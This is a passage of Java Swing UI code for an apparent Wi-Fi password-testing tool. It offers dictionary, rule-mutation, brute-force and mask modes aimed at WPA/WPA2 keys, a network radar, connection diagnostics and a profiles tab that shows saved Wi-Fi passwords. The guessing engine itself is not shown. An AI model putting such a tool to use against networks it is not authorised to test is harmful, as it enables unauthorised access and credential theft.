        JPanel modeRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 0));
        modeRow.setOpaque(false);
        modeRow.setAlignmentX(Component.LEFT_ALIGNMENT);
        JLabel modeLbl = new JLabel(t("lbl.mode"));
        modeLbl.setFont(FONT_BODY_BOLD);
        modeLbl.setForeground(TEXT_SECONDARY);
        modeRow.add(modeLbl);
        modeCombo = new JComboBox<>(new String[]{MODE_DICT, MODE_RULES, MODE_BRUTE, MODE_MASK});
        styleCombo(modeCombo);
        modeCombo.addActionListener(e -> onModeChanged());
        modeRow.add(modeCombo);

        modeRow.add(Box.createHorizontalStrut(16));
        JLabel algoLbl = new JLabel(t("lbl.algorithm"));
        algoLbl.setFont(FONT_BODY_BOLD);
        algoLbl.setForeground(TEXT_SECONDARY);
        modeRow.add(algoLbl);
        algoCombo = new JComboBox<>(new String[]{ t("alg.sequential"), t("alg.smart"), t("alg.common") });
        styleCombo(algoCombo);
        algoCombo.setToolTipText(t("alg.tip"));
        modeRow.add(algoCombo);
        clampHeight(modeRow);
        stack.add(modeRow);
        stack.add(Box.createVerticalStrut(10));

        // Wordlist row (shared by Dictionary & Rules)
        JPanel wlRow = new JPanel(new BorderLayout(8, 0));
        wlRow.setOpaque(false);
        wlRow.setAlignmentX(Component.LEFT_ALIGNMENT);

        wordlistField = new RoundTextField("wordlist.txt");
        wordlistField.setFont(FONT_BODY);
        wordlistField.getDocument().addDocumentListener(new SimpleDoc(() -> { lastWordlistModified = -1; recomputeEstimate(); }));
        wlRow.add(wordlistField, BorderLayout.CENTER);

        JPanel wlButtons = new JPanel(new FlowLayout(FlowLayout.RIGHT, 6, 0));
        wlButtons.setOpaque(false);
        browseButton = createStyledButton(t("btn.browse"), ButtonStyle.GHOST);
        browseButton.addActionListener(e -> browseWordlist());
        wlButtons.add(browseButton);
        editButton = createStyledButton(t("btn.edit"), ButtonStyle.GHOST);
        editButton.setIcon(new VectorIcon(VectorIcon.Kind.EDIT, 13, null));
        editButton.setIconTextGap(8);
        editButton.setToolTipText("Open file in editor (Notepad) - edits are auto-synced");
        editButton.addActionListener(e -> editWordlist());
        wlButtons.add(editButton);
        wlRow.add(wlButtons, BorderLayout.EAST);
        clampHeight(wlRow);

        wordlistLabel = new JLabel(t("lbl.wordlist"));
        wordlistLabel.setFont(FONT_SMALL);
        wordlistLabel.setForeground(TEXT_MUTED);
        wordlistLabel.setAlignmentX(Component.LEFT_ALIGNMENT);
        wordlistLabel.setBorder(new EmptyBorder(0, 2, 4, 0));
        stack.add(wordlistLabel);
        stack.add(wlRow);
        stack.add(Box.createVerticalStrut(10));

        // Mode-specific config cards
        modeCardLayout = new CardLayout();
        modeConfigCards = new JPanel(modeCardLayout);
        modeConfigCards.setOpaque(false);
        modeConfigCards.setAlignmentX(Component.LEFT_ALIGNMENT);
        modeConfigCards.add(buildEmptyCard("Reads one password per line from the wordlist file above."), MODE_DICT);
        modeConfigCards.add(buildEmptyCard("Expands each wordlist entry with mutations: capitalization, leetspeak, and common suffixes (1, 123, !, 2024…)."), MODE_RULES);
        modeConfigCards.add(buildBruteCard(), MODE_BRUTE);
        modeConfigCards.add(buildMaskCard(), MODE_MASK);
        clampHeight(modeConfigCards);
        stack.add(modeConfigCards);

        content.add(stack, BorderLayout.NORTH);

        // ---- South: action buttons (right) ----
        JPanel bottom = new JPanel(new BorderLayout());
        bottom.setOpaque(false);

        JPanel actionRow = new JPanel(new FlowLayout(FlowLayout.RIGHT, 8, 4));
        actionRow.setOpaque(false);
        startButton = createStyledButton(t("btn.start"), ButtonStyle.SUCCESS);
        startButton.setIcon(new VectorIcon(VectorIcon.Kind.PLAY, 13, null));
        startButton.setIconTextGap(8);
        startButton.addActionListener(e -> startTesting());
        actionRow.add(startButton);
        pauseButton = createStyledButton(t("btn.pause"), ButtonStyle.GHOST);
        pauseButton.setIcon(new VectorIcon(VectorIcon.Kind.PAUSE, 13, null));
        pauseButton.setIconTextGap(8);
        pauseButton.setEnabled(false);
        pauseButton.addActionListener(e -> togglePause());
        actionRow.add(pauseButton);
        stopButton = createStyledButton(t("btn.stop"), ButtonStyle.DANGER);
        stopButton.setIcon(new VectorIcon(VectorIcon.Kind.STOP, 12, null));
        stopButton.setIconTextGap(8);
        stopButton.setEnabled(false);
        stopButton.addActionListener(e -> {
            stopRequested = true;
            paused = false;
            stopButton.setEnabled(false);
            pauseButton.setEnabled(false);
            setStatus("Stopping", ACCENT_WARN);
        });
        actionRow.add(stopButton);
        bottom.add(actionRow, BorderLayout.EAST);
        content.add(bottom, BorderLayout.SOUTH);

        card.add(content, BorderLayout.CENTER);
        clampHeight(card);
        return card;
    }

    private JPanel buildEmptyCard(String note) {
        JPanel p = new JPanel(new BorderLayout());
        p.setOpaque(false);
        JLabel l = new JLabel("<html><div style='width:640px'>" + note + "</div></html>");
        l.setFont(FONT_SMALL);
        l.setForeground(TEXT_MUTED);
        l.setBorder(new EmptyBorder(2, 2, 2, 2));
        p.add(l, BorderLayout.CENTER);
        return p;
    }

    private JPanel buildBruteCard() {
        JPanel p = new JPanel();
        p.setOpaque(false);
        p.setLayout(new BoxLayout(p, BoxLayout.Y_AXIS));

        JPanel charsets = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 2));
        charsets.setOpaque(false);
        charsets.setAlignmentX(Component.LEFT_ALIGNMENT);
        JLabel csLbl = new JLabel("Character sets");
        csLbl.setFont(FONT_SMALL);
        csLbl.setForeground(TEXT_SECONDARY);
        charsets.add(csLbl);
        cbDigits = styledCheck("0-9", true);
        cbLower = styledCheck("a-z", false);
        cbUpper = styledCheck("A-Z", false);
        cbSymbols = styledCheck("!@#", false);
        ActionListener recalc = e -> recomputeEstimate();
        cbDigits.addActionListener(recalc);
        cbLower.addActionListener(recalc);
        cbUpper.addActionListener(recalc);
        cbSymbols.addActionListener(recalc);
        charsets.add(cbDigits);
        charsets.add(cbLower);
        charsets.add(cbUpper);
        charsets.add(cbSymbols);
        clampHeight(charsets);
        p.add(charsets);

        JPanel lenRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 2));
        lenRow.setOpaque(false);
        lenRow.setAlignmentX(Component.LEFT_ALIGNMENT);
        JLabel lenLbl = new JLabel("Length  min");
        lenLbl.setFont(FONT_SMALL);
        lenLbl.setForeground(TEXT_SECONDARY);
        lenRow.add(lenLbl);
        bfMinSpinner = new JSpinner(new SpinnerNumberModel(8, 1, 63, 1));
        bfMinSpinner.setPreferredSize(new Dimension(66, 34));
        styleSpinner(bfMinSpinner);
        bfMinSpinner.addChangeListener(e -> recomputeEstimate());
        lenRow.add(bfMinSpinner);
        JLabel maxLbl = new JLabel("max");
        maxLbl.setFont(FONT_SMALL);
        maxLbl.setForeground(TEXT_SECONDARY);
        lenRow.add(maxLbl);
        bfMaxSpinner = new JSpinner(new SpinnerNumberModel(8, 1, 63, 1));
        bfMaxSpinner.setPreferredSize(new Dimension(66, 34));
        styleSpinner(bfMaxSpinner);
        bfMaxSpinner.addChangeListener(e -> recomputeEstimate());
        lenRow.add(bfMaxSpinner);
        JLabel warn = new JLabel("  (WPA/WPA2 needs ≥ 8 chars)");
        warn.setFont(FONT_SMALL);
        warn.setForeground(TEXT_MUTED);
        lenRow.add(warn);
        clampHeight(lenRow);
        p.add(lenRow);
        return p;
    }

    private JPanel buildMaskCard() {
        JPanel p = new JPanel(new BorderLayout(8, 4));
        p.setOpaque(false);
        JLabel lbl = new JLabel("Pattern");
        lbl.setFont(FONT_SMALL);
        lbl.setForeground(TEXT_SECONDARY);
        p.add(lbl, BorderLayout.NORTH);
        maskField = new RoundTextField("?d?d?d?d?d?d?d?d");
        maskField.setFont(FONT_MONO);
        maskField.getDocument().addDocumentListener(new SimpleDoc(() -> recomputeEstimate()));
        p.add(maskField, BorderLayout.CENTER);
        JLabel help = new JLabel("<html><div style='width:640px;color:#6C7484'>"
                + "?d = digit &nbsp; ?l = lower &nbsp; ?u = upper &nbsp; ?s = symbol &nbsp; ?a = alphanumeric. "
                + "Other characters are literal. Example: <span style='color:#A7AFBE'>pass?d?d?d?d</span></div></html>");
        help.setFont(FONT_SMALL);
        help.setBorder(new EmptyBorder(4, 2, 0, 0));
        p.add(help, BorderLayout.SOUTH);
        clampHeight(p);
        return p;
    }

    private JPanel createStatsSection() {
        JPanel card = createCard(t("sec.progress"), VectorIcon.Kind.CHART);
        JPanel content = new JPanel(new BorderLayout(0, 14));
        content.setOpaque(false);

        JPanel statsGrid = new JPanel(new GridLayout(1, 6, 10, 0));
        statsGrid.setOpaque(false);
        totalLabel = new JLabel("0");
        doneLabel = new JLabel("0");
        remainingLabel = new JLabel("0");
        elapsedLabel = new JLabel("00:00:00");
        etaLabel = new JLabel("--:--:--");
        speedLabel = new JLabel("0/min");
        statsGrid.add(createStatTile(t("stat.total"), totalLabel, TEXT_PRIMARY));
        statsGrid.add(createStatTile(t("stat.tested"), doneLabel, ACCENT));
        statsGrid.add(createStatTile(t("stat.remaining"), remainingLabel, ACCENT_WARN));
        statsGrid.add(createStatTile(t("stat.elapsed"), elapsedLabel, TEXT_PRIMARY));
        statsGrid.add(createStatTile(t("stat.eta"), etaLabel, TEXT_SECONDARY));
        statsGrid.add(createStatTile(t("stat.speed"), speedLabel, ACCENT_SUCCESS));
        content.add(statsGrid, BorderLayout.NORTH);

        progressBar = new JProgressBar(0, 100);
        progressBar.setValue(0);
        progressBar.setStringPainted(true);
        progressBar.setString("0%");
        progressBar.setFont(FONT_SMALL);
        progressBar.setForeground(ACCENT);
        progressBar.setPreferredSize(new Dimension(0, 20));
        progressBar.setBorder(null);
        progressBar.setUI(new RoundProgressUI());
        content.add(progressBar, BorderLayout.CENTER);

        currentPasswordLabel = new JLabel(" ");
        currentPasswordLabel.setFont(FONT_SMALL);
        currentPasswordLabel.setForeground(TEXT_MUTED);
        content.add(currentPasswordLabel, BorderLayout.SOUTH);

        card.add(content, BorderLayout.CENTER);
        clampHeight(card);
        return card;
    }

    private JPanel createLogSection() {
        JPanel card = createCard(t("sec.log"), VectorIcon.Kind.LOG);
        Component headerLabel = ((BorderLayout) card.getLayout()).getLayoutComponent(BorderLayout.NORTH);
        card.remove(headerLabel);

        JPanel headerRow = new JPanel(new BorderLayout());
        headerRow.setOpaque(false);
        headerRow.setBorder(new EmptyBorder(0, 0, 10, 0));
        headerRow.add(headerLabel, BorderLayout.WEST);

        JPanel logButtons = new JPanel(new FlowLayout(FlowLayout.RIGHT, 6, 0));
        logButtons.setOpaque(false);
        JButton copyLogsButton = createStyledButton(t("btn.copy"), ButtonStyle.GHOST);
        copyLogsButton.setIcon(new VectorIcon(VectorIcon.Kind.COPY, 13, null));
        copyLogsButton.setIconTextGap(8);
        copyLogsButton.addActionListener(e -> {
            if (logArea.getText().isEmpty()) return;
            copyLog();
            copyLogsButton.setText(t("btn.copied"));
            copyLogsButton.setIcon(new VectorIcon(VectorIcon.Kind.CHECK, 13, ACCENT_SUCCESS));
            javax.swing.Timer reset = new javax.swing.Timer(1500, ev -> {
                copyLogsButton.setText(t("btn.copy"));
                copyLogsButton.setIcon(new VectorIcon(VectorIcon.Kind.COPY, 13, null));
            });
            reset.setRepeats(false);
            reset.start();
        });
        logButtons.add(copyLogsButton);
        JButton clearLogsButton = createStyledButton(t("btn.clear"), ButtonStyle.GHOST);
        clearLogsButton.setIcon(new VectorIcon(VectorIcon.Kind.CLEAR, 12, null));
        clearLogsButton.setIconTextGap(8);
        clearLogsButton.addActionListener(e -> logArea.setText(""));
        logButtons.add(clearLogsButton);
        headerRow.add(logButtons, BorderLayout.EAST);
        card.add(headerRow, BorderLayout.NORTH);

        logArea = new JTextArea();
        logArea.setEditable(false);
        logArea.setFont(FONT_MONO);
        logArea.setBackground(LOG_BG);
        logArea.setForeground(LOG_FG);
        logArea.setCaretColor(ACCENT);
        logArea.setBorder(new EmptyBorder(10, 12, 10, 12));
        logArea.setLineWrap(true);
        logArea.setWrapStyleWord(true);

        JScrollPane logScroll = new JScrollPane(logArea);
        logScroll.setPreferredSize(new Dimension(0, 200));
        logScroll.setBorder(new RoundBorder(ARC - 4, BORDER_COLOR));
        logScroll.getViewport().setBackground(LOG_BG);
        styleScrollBar(logScroll);
        card.add(logScroll, BorderLayout.CENTER);
        clampHeight(card);
        return card;
    }

    // ==================== Radar / Playground Tab ====================

    private JComponent createRadarTab() {
        JPanel panel = new JPanel(new BorderLayout(14, 0));
        panel.setBackground(BG_DARK);
        panel.setBorder(new EmptyBorder(18, 20, 20, 20));

        // --- Left: the radar scope card ---
        RoundedPanel scopeCard = new RoundedPanel(ARC, BG_CARD);
        scopeCard.setBorderColor(BORDER_SUBTLE);
        scopeCard.setLayout(new BorderLayout(0, 10));
        scopeCard.setBorder(new EmptyBorder(14, 16, 14, 16));

        JPanel scopeHeader = new JPanel(new BorderLayout());
        scopeHeader.setOpaque(false);
        JLabel scopeTitle = new JLabel(t("sec.radar"));
        scopeTitle.setFont(FONT_SECTION);
        scopeTitle.setForeground(TEXT_MUTED);
        scopeTitle.setIcon(new VectorIcon(VectorIcon.Kind.WIFI, 15, TEXT_SECONDARY));
        scopeTitle.setIconTextGap(8);
        scopeHeader.add(scopeTitle, BorderLayout.WEST);
        JButton rescan = createStyledButton(t("btn.rescan"), ButtonStyle.PRIMARY);
        rescan.addActionListener(e -> scanNetworks());
        JPanel rescanWrap = new JPanel(new FlowLayout(FlowLayout.RIGHT, 0, 0));
        rescanWrap.setOpaque(false);
        rescanWrap.add(rescan);
        scopeHeader.add(rescanWrap, BorderLayout.EAST);
        scopeCard.add(scopeHeader, BorderLayout.NORTH);

        radarPanel = new RadarPanel();
        radarPanel.setPreferredSize(new Dimension(460, 460));
        scopeCard.add(radarPanel, BorderLayout.CENTER);

        // Compass heading control + disclaimer
        JPanel scopeBottom = new JPanel();
        scopeBottom.setOpaque(false);
        scopeBottom.setLayout(new BoxLayout(scopeBottom, BoxLayout.Y_AXIS));

        JPanel headingRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 2));
        headingRow.setOpaque(false);
        headingRow.setAlignmentX(Component.LEFT_ALIGNMENT);
        JLabel facing = new JLabel(t("lbl.facing"));
        facing.setFont(FONT_SMALL);
        facing.setForeground(TEXT_SECONDARY);
        headingRow.add(facing);
        JSlider headingSlider = new JSlider(0, 359, 0);
        headingSlider.setOpaque(false);
        headingSlider.setPreferredSize(new Dimension(230, 26));
        headingSlider.setForeground(ACCENT);
        JLabel headingVal = new JLabel("N  0°");
        headingVal.setFont(FONT_SMALL);
        headingVal.setForeground(TEXT_MUTED);
        headingSlider.addChangeListener(e -> {
            int d = headingSlider.getValue();
            radarPanel.setHeading(d);
            headingVal.setText(compassLabel(d) + "  " + d + "°");
        });
        headingRow.add(headingSlider);
        headingRow.add(headingVal);
        headingRow.setMaximumSize(new Dimension(Integer.MAX_VALUE, 30));
        scopeBottom.add(headingRow);

        JLabel note = new JLabel("<html><div style='width:430px;color:#6C7484'>"
                + "Distances are <b>estimated</b> from signal strength; blip positions are a stable layout, "
                + "not a real compass bearing (Wi-Fi gives no angle-of-arrival). The compass is manual.</div></html>");
        note.setFont(FONT_SMALL);
        note.setBorder(new EmptyBorder(4, 2, 0, 0));
        note.setAlignmentX(Component.LEFT_ALIGNMENT);
        scopeBottom.add(note);
        scopeCard.add(scopeBottom, BorderLayout.SOUTH);

        panel.add(scopeCard, BorderLayout.CENTER);

        // --- Right: legend / detail list ---
        RoundedPanel sideCard = new RoundedPanel(ARC, BG_CARD);
        sideCard.setBorderColor(BORDER_SUBTLE);
        sideCard.setLayout(new BorderLayout(0, 10));
        sideCard.setBorder(new EmptyBorder(14, 16, 14, 16));
        sideCard.setPreferredSize(new Dimension(320, 0));

        JPanel sideHeader = new JPanel(new BorderLayout());
        sideHeader.setOpaque(false);
        JLabel sideTitle = new JLabel(t("sec.networks"));
        sideTitle.setFont(FONT_SECTION);
        sideTitle.setForeground(TEXT_MUTED);
        sideTitle.setIcon(new VectorIcon(VectorIcon.Kind.CHART, 15, TEXT_SECONDARY));
        sideTitle.setIconTextGap(8);
        sideHeader.add(sideTitle, BorderLayout.WEST);
        radarSummary = new JLabel("—");
        radarSummary.setFont(FONT_SMALL);
        radarSummary.setForeground(TEXT_MUTED);
        sideHeader.add(radarSummary, BorderLayout.EAST);
        sideCard.add(sideHeader, BorderLayout.NORTH);

        radarLegend = new JPanel();
        radarLegend.setOpaque(false);
        radarLegend.setLayout(new BoxLayout(radarLegend, BoxLayout.Y_AXIS));
        JPanel legendWrap = new JPanel(new BorderLayout());
        legendWrap.setOpaque(false);
        legendWrap.add(radarLegend, BorderLayout.NORTH);
        JScrollPane legendScroll = new JScrollPane(legendWrap);
        legendScroll.setBorder(null);
        legendScroll.getViewport().setBackground(BG_CARD);
        legendScroll.getVerticalScrollBar().setUnitIncrement(16);
        styleScrollBar(legendScroll);
        sideCard.add(legendScroll, BorderLayout.CENTER);

        panel.add(sideCard, BorderLayout.EAST);

        SwingUtilities.invokeLater(this::refreshRadar);
        return panel;
    }

    private static String compassLabel(int deg) {
        String[] dirs = {"N", "NE", "E", "SE", "S", "SW", "W", "NW"};
        return dirs[(int) Math.round(deg / 45.0) % 8];
    }

    private static Color bandColor(WiFiNetwork n) {
        String b = n.bandLabel();
        if (b.startsWith("2.4")) return ACCENT_WARN;
        if (b.startsWith("5")) return ACCENT;
        if (b.startsWith("6")) return new Color(0xB4, 0x8C, 0xFF);
        return TEXT_SECONDARY;
    }

    /** Rebuilds the radar blips and the side legend from the latest scan results. */
    private void refreshRadar() {
        if (radarPanel == null) return;
        List<WiFiNetwork> nets = new ArrayList<>(allNetworks);
        nets.sort((a, b) -> Integer.compare(b.signalPercent(), a.signalPercent()));
        radarPanel.setNetworks(nets);
        radarPanel.repaint();

        if (radarSummary != null) {
            radarSummary.setText(nets.isEmpty() ? "no scan yet" : nets.size() + " found");
        }
        if (radarLegend != null) {
            radarLegend.removeAll();
            if (nets.isEmpty()) {
                JLabel empty = new JLabel("<html><div style='width:280px;color:#6C7484'>"
                        + "No networks yet. Hit <b>Rescan</b> (or Scan on the Tester tab) to populate the radar.</div></html>");
                empty.setFont(FONT_SMALL);
                empty.setBorder(new EmptyBorder(6, 2, 6, 2));
                radarLegend.add(empty);
            } else {
                for (WiFiNetwork n : nets) {
                    radarLegend.add(buildLegendRow(n));
                    radarLegend.add(Box.createVerticalStrut(8));
                }
            }
            radarLegend.revalidate();
            radarLegend.repaint();
        }
    }

    private JComponent buildLegendRow(WiFiNetwork n) {
        RoundedPanel row = new RoundedPanel(10, BG_INPUT);
        row.setBorderColor(BORDER_SUBTLE);
        row.setLayout(new BorderLayout(10, 0));
        row.setBorder(new EmptyBorder(9, 11, 9, 11));
        row.setAlignmentX(Component.LEFT_ALIGNMENT);
        row.setMaximumSize(new Dimension(Integer.MAX_VALUE, 64));

        JLabel dot = new JLabel(new VectorIcon(VectorIcon.Kind.WIFI, 16, bandColor(n)));
        row.add(dot, BorderLayout.WEST);

        JPanel text = new JPanel();
        text.setOpaque(false);
        text.setLayout(new BoxLayout(text, BoxLayout.Y_AXIS));
        JLabel name = new JLabel(n.ssid == null || n.ssid.isEmpty() ? "(hidden)" : n.ssid);
        name.setFont(FONT_BODY_BOLD);
        name.setForeground(TEXT_PRIMARY);
        name.setAlignmentX(Component.LEFT_ALIGNMENT);
        int pct = n.signalPercent();
        double dist = n.estimatedDistanceMeters();
        String distStr = dist < 0 ? "—" : (dist < 10 ? String.format("~%.1f m", dist) : String.format("~%.0f m", dist));
        String gen = n.genLabel();
        int ch = n.channelNum();
        StringBuilder meta = new StringBuilder();
        meta.append(pct < 0 ? "signal —" : pct + "%");
        meta.append("   ·   ").append(distStr);
        meta.append("   ·   ").append(n.bandLabel());
        if (ch > 0) meta.append("   ·   ch ").append(ch);
        if (!gen.isEmpty()) meta.append("   ·   ").append(gen);
        JLabel metaLbl = new JLabel(meta.toString());
        metaLbl.setFont(FONT_SMALL);
        metaLbl.setForeground(TEXT_SECONDARY);
        metaLbl.setAlignmentX(Component.LEFT_ALIGNMENT);
        text.add(name);
        text.add(Box.createVerticalStrut(3));
        text.add(metaLbl);
        row.add(text, BorderLayout.CENTER);
        return row;
    }

    // ==================== Tab lifecycle ====================

    private void onTabChanged() {
        int idx = currentTab;
        if (radarPanel != null) {
            if (idx == 1) { refreshRadar(); radarPanel.start(); } else radarPanel.stop();
        }
        if (idx == 2) {
            refreshConnection();
            if (connAutoRefresh != null && connAutoRefresh.isSelected()) connTimer.start();
        } else if (connTimer != null) {
            connTimer.stop();
        }
        if (idx == 3) refreshProfiles();
    }

    // ==================== Connection Tab ====================

    private JComponent createConnectionTab() {
        JPanel bodyC = new JPanel();
        bodyC.setLayout(new BoxLayout(bodyC, BoxLayout.Y_AXIS));
        bodyC.setBackground(BG_DARK);
        bodyC.setBorder(new EmptyBorder(18, 20, 20, 20));

        // --- Live connection card ---
        JPanel link = createCard(t("sec.conn"), VectorIcon.Kind.WIFI);
        JPanel lc = new JPanel(new BorderLayout(0, 12));
        lc.setOpaque(false);

        JPanel ctl = new JPanel(new FlowLayout(FlowLayout.RIGHT, 8, 0));
        ctl.setOpaque(false);
        connAutoRefresh = styledCheck("Auto-refresh", true);
        connAutoRefresh.addActionListener(e -> {
            if (connAutoRefresh.isSelected() && currentTab == 2) connTimer.start();
            else connTimer.stop();
        });
        ctl.add(connAutoRefresh);
        JButton refreshBtn = createStyledButton(t("btn.refresh"), ButtonStyle.GHOST);
        refreshBtn.addActionListener(e -> refreshConnection());
        ctl.add(refreshBtn);
        JButton discBtn = createStyledButton(t("btn.disconnect"), ButtonStyle.DANGER);
        discBtn.addActionListener(e -> { disconnectWifi(); javax.swing.Timer t = new javax.swing.Timer(900, ev -> refreshConnection()); t.setRepeats(false); t.start(); });
        ctl.add(discBtn);
        lc.add(ctl, BorderLayout.NORTH);

        JPanel grid = new JPanel(new GridLayout(2, 4, 10, 10));
        grid.setOpaque(false);
        cSsid = infoValue("—"); cState = infoValue("—"); cSignal = infoValue("—"); cBand = infoValue("—");
        cChannel = infoValue("—"); cRadio = infoValue("—"); cRx = infoValue("—"); cTx = infoValue("—");
        grid.add(infoTile("SSID", cSsid));
        grid.add(infoTile("STATE", cState));
        grid.add(infoTile("SIGNAL", cSignal));
        grid.add(infoTile("BAND", cBand));
        grid.add(infoTile("CHANNEL", cChannel));
        grid.add(infoTile("RADIO", cRadio));
        grid.add(infoTile("RX RATE", cRx));
        grid.add(infoTile("TX RATE", cTx));
        lc.add(grid, BorderLayout.CENTER);
        link.add(lc, BorderLayout.CENTER);
        clampHeight(link);
        bodyC.add(link);
        bodyC.add(Box.createVerticalStrut(14));

        // --- Signal sparkline card ---
        JPanel sigCard = createCard(t("sec.signal"), VectorIcon.Kind.CHART);
        signalSpark = new Sparkline();
        signalSpark.setPreferredSize(new Dimension(0, 130));
        sigCard.add(signalSpark, BorderLayout.CENTER);
        clampHeight(sigCard);
        bodyC.add(sigCard);
        bodyC.add(Box.createVerticalStrut(14));

        // --- IP / routing card ---
        JPanel ipCard = createCard(t("sec.ip"), VectorIcon.Kind.LOG);
        JPanel ig = new JPanel(new GridLayout(1, 5, 10, 10));
        ig.setOpaque(false);
        cIpv4 = infoValue("—"); cGateway = infoValue("—"); cDns = infoValue("—"); cMac = infoValue("—"); cPing = infoValue("—");
        ig.add(infoTile("IPv4 ADDRESS", cIpv4));
        ig.add(infoTile("GATEWAY", cGateway));
        ig.add(infoTile("DNS", cDns));
        ig.add(infoTile("ADAPTER MAC", cMac));
        ig.add(infoTile("GATEWAY PING", cPing));
        ipCard.add(ig, BorderLayout.CENTER);
        clampHeight(ipCard);
        bodyC.add(ipCard);

        JScrollPane scroll = new JScrollPane(bodyC,
                JScrollPane.VERTICAL_SCROLLBAR_AS_NEEDED, JScrollPane.HORIZONTAL_SCROLLBAR_NEVER);
        scroll.setBorder(null);
        scroll.getViewport().setBackground(BG_DARK);
        scroll.getVerticalScrollBar().setUnitIncrement(18);
        styleScrollBar(scroll);
        return scroll;
    }

    private JLabel infoValue(String init) {
        JLabel l = new JLabel(init);
        l.setFont(FONT_BODY_BOLD);
        l.setForeground(TEXT_PRIMARY);
        return l;
    }

    private JPanel infoTile(String title, JLabel value) {
        RoundedPanel tile = new RoundedPanel(10, BG_INPUT);
        tile.setBorderColor(BORDER_SUBTLE);
        tile.setLayout(new BoxLayout(tile, BoxLayout.Y_AXIS));
        tile.setBorder(new EmptyBorder(11, 13, 11, 13));
        JLabel t = new JLabel(title);
        t.setFont(FONT_STAT_LABEL);
        t.setForeground(TEXT_MUTED);
        t.setAlignmentX(Component.LEFT_ALIGNMENT);
        value.setAlignmentX(Component.LEFT_ALIGNMENT);
        tile.add(t);
        tile.add(Box.createVerticalStrut(5));
        tile.add(value);
        return tile;
    }

    private void refreshConnection() {
        new Thread(() -> {
            Map<String, String> iff = getInterfaceInfo();
            String[] ip = parseWifiIp();
            lastGateway = ip[1];
            String ping = (ip[1] != null && !ip[1].isEmpty()) ? pingHost(ip[1]) : "—";
            SwingUtilities.invokeLater(() -> applyConnection(iff, ip, ping));
        }).start();
    }

    private void applyConnection(Map<String, String> iff, String[] ip, String ping) {
        String state = val(iff, "State");
        boolean conn = state.toLowerCase().contains("connect") && !state.toLowerCase().contains("dis");
        cState.setText(state.isEmpty() ? "—" : capitalize(state));
        cState.setForeground(conn ? ACCENT_SUCCESS : TEXT_SECONDARY);
        cSsid.setText(conn ? val(iff, "SSID") : "—");
        String sigStr = val(iff, "Signal");
        cSignal.setText(conn ? sigStr : "—");
        cBand.setText(conn ? val(iff, "Band") : "—");
        cChannel.setText(conn ? val(iff, "Channel") : "—");
        cRadio.setText(conn ? val(iff, "Radio type") : "—");
        cRx.setText(conn ? val(iff, "Receive rate (Mbps)") : "—");
        cTx.setText(conn ? val(iff, "Transmit rate (Mbps)") : "—");
        cIpv4.setText(blankDash(ip[0]));
        cGateway.setText(blankDash(ip[1]));
        cDns.setText(blankDash(ip[2]));
        cMac.setText(blankDash(ip[3]));
        cPing.setText(ping == null || ping.isEmpty() ? "—" : ping);
        if (signalSpark != null) {
            int sig = -1;
            Matcher m = Pattern.compile("(\\d+)").matcher(sigStr);
            if (m.find()) sig = Integer.parseInt(m.group(1));
            signalSpark.add(conn && sig >= 0 ? sig : 0);
        }
    }

    // ==================== Profiles Tab ====================

    private JComponent createProfilesTab() {
        JPanel panel = new JPanel(new BorderLayout(14, 0));
        panel.setBackground(BG_DARK);
        panel.setBorder(new EmptyBorder(18, 20, 20, 20));

        // Left: saved profile list
        JPanel listCard = createCard(t("sec.saved"), VectorIcon.Kind.LOG);
        listCard.setPreferredSize(new Dimension(300, 0));
        JPanel lc = new JPanel(new BorderLayout(0, 10));
        lc.setOpaque(false);
        JButton reloadBtn = createStyledButton(t("btn.reload"), ButtonStyle.PRIMARY);
        reloadBtn.addActionListener(e -> refreshProfiles());
        JPanel reloadWrap = new JPanel(new FlowLayout(FlowLayout.LEFT, 0, 0));
        reloadWrap.setOpaque(false);
        reloadWrap.add(reloadBtn);
        lc.add(reloadWrap, BorderLayout.NORTH);

        profileJList.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        profileJList.setBackground(BG_INPUT);
        profileJList.setForeground(TEXT_PRIMARY);
        profileJList.setFont(FONT_BODY);
        profileJList.setFixedCellHeight(38);
        profileJList.setBorder(new EmptyBorder(4, 4, 4, 4));
        profileJList.setCellRenderer(new DefaultListCellRenderer() {
            @Override public Component getListCellRendererComponent(JList<?> list, Object value, int index,
                    boolean isSelected, boolean cellHasFocus) {
                JLabel l = (JLabel) super.getListCellRendererComponent(list, value, index, isSelected, cellHasFocus);
                l.setBorder(new EmptyBorder(5, 10, 5, 10));
                l.setOpaque(true);
                l.setIcon(new VectorIcon(VectorIcon.Kind.LOCK, 14, isSelected ? Color.WHITE : TEXT_SECONDARY));
                l.setIconTextGap(9);
                if (isSelected) { l.setBackground(new Color(ACCENT.getRed(), ACCENT.getGreen(), ACCENT.getBlue(), 55)); l.setForeground(Color.WHITE); }
                else { l.setBackground(index % 2 == 0 ? BG_INPUT : BG_INPUT_ALT); l.setForeground(TEXT_PRIMARY); }
                return l;
            }
        });
        profileJList.addListSelectionListener(e -> { if (!e.getValueIsAdjusting()) loadProfileDetails(profileJList.getSelectedValue()); });
        JScrollPane listScroll = new JScrollPane(profileJList);
        listScroll.setBorder(new RoundBorder(ARC - 4, BORDER_COLOR));
        listScroll.getViewport().setBackground(BG_INPUT);
        styleScrollBar(listScroll);
        lc.add(listScroll, BorderLayout.CENTER);
        listCard.add(lc, BorderLayout.CENTER);
        panel.add(listCard, BorderLayout.WEST);

        // Right: details + actions
        JPanel detailCard = createCard(t("sec.details"), VectorIcon.Kind.TARGET);
        JPanel dc = new JPanel();
        dc.setOpaque(false);
        dc.setLayout(new BoxLayout(dc, BoxLayout.Y_AXIS));

        pfName = detailLine(dc, "Network");
        pfAuth = detailLine(dc, "Authentication");
        pfCipher = detailLine(dc, "Cipher");
        pfConnectMode = detailLine(dc, "Connect mode");

        JLabel keyLbl = new JLabel("Saved password");
        keyLbl.setFont(FONT_SMALL);
        keyLbl.setForeground(TEXT_MUTED);
        keyLbl.setAlignmentX(Component.LEFT_ALIGNMENT);
        keyLbl.setBorder(new EmptyBorder(8, 0, 4, 0));
        dc.add(keyLbl);

        JPanel keyRow = new JPanel(new BorderLayout(8, 0));
        keyRow.setOpaque(false);
        keyRow.setAlignmentX(Component.LEFT_ALIGNMENT);
        keyRow.setMaximumSize(new Dimension(Integer.MAX_VALUE, 40));
        pfKeyField = new RoundTextField("");
        pfKeyField.setFont(FONT_MONO);
        pfKeyField.setEditable(false);
        keyRow.add(pfKeyField, BorderLayout.CENTER);
